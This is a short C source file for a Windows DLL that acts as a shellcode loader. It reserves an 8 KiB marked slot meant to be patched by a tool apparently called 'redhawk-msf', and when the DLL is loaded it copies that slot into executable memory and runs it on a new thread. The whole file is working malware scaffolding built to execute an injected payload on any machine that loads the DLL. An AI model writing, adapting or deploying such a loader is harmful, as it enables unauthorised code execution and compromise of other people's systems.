#include <windows.h>

/* Shellcode slot patched by redhawk-msf: 8 KiB, marker at the first byte.
 * volatile stops GCC from folding the copy into a constant pool, which would
 * leave the patched slot unused at runtime. */
__attribute__((used, section(".rdata"))) static const volatile unsigned char sc[8192] = {
    'R', 'H', 'S', 'C', '0', '0', '0', '1',
    'M', 'A', 'R', 'K', 'E', 'R', '!', '!'
};

static void load_sc(void *m) {
    unsigned char *dst = (unsigned char *)m;
    for (unsigned i = 0; i < sizeof(sc); i++) dst[i] = sc[i];
}

static DWORD WINAPI run_shellcode(LPVOID unused) {
    (void)unused;
    void *m = VirtualAlloc(NULL, sizeof(sc), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!m) return 1;
    load_sc(m);
    ((void (__stdcall *)(void))m)();
    return 0;
}

BOOL WINAPI DllMain(HINSTANCE module, DWORD reason, LPVOID reserved) {
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(module);
        HANDLE t = CreateThread(NULL, 0, run_shellcode, NULL, 0, NULL);
        if (t) CloseHandle(t);
    }
    return TRUE;
}
